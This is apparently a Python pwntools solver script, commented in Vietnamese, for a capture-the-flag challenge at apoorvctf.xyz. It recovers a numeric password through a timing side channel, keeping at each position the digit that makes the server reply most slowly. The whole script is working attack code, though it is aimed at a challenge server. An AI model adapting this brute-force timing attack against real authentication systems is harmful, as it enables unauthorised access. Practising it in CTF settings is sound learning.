from pwn import *
import time

host = 'chals3.apoorvctf.xyz'
port = 9001
SAMPLES = 1 # Độ trễ 0.8s là quá rõ ràng, chỉ cần 1 sample là đủ

def get_io():
    try:
        io = remote(host, port, level='error')
        io.recvuntil(b"Please enter the password:")
        return io
    except:
        return None

def solve():
    # Khôi phục từ kết quả đúng trước khi bị lỗi
    found_password = "93"
    digits = "0123456789"
    io = get_io()

    print(f"[+] Bắt đầu lại với prefix: {found_password}")

    while True:
        results = []
        for d in digits:
            test_val = found_password + d
            total_time = 0
            
            for _ in range(SAMPLES):
                if io is None: io = get_io()
                
                try:
                    start = time.perf_counter()
                    io.sendline(test_val.encode())
                    
                    # TĂNG TIMEOUT LÊN 20s!
                    # Nếu password dài 10 số, server sẽ ngâm tới 8 giây.
                    resp = io.recvuntil(b"password:", timeout=20) 
                    end = time.perf_counter()
                    
                    if b"apoorv{" in resp:
                        print(f"\n[!] FLAG TÌM THẤY: {resp.decode().strip()}")
                        return

                    total_time += (end - start)
                except (EOFError, Exception):
                    if io: io.close()
                    io = get_io()
                    continue
            
            avg_time = total_time / SAMPLES
            results.append((avg_time, d))
            print(f"Thử {test_val}: {avg_time:.4f}s")

        # Chọn ký tự có thời gian phản hồi trễ nhất
        best_digit = max(results, key=lambda x: x[0])[1]
        found_password += best_digit
        print(f"[*] Password hiện tại: {found_password}")
        
        # Nếu thời gian phản hồi quá lâu và không tăng nữa, có thể đã tới lúc server trả flag nhưng kẹt buffer
        # Code sẽ tự handle ở phần check chữ 'apoorv{' phía trên.

    if io: io.close()

if __name__ == "__main__":
    solve()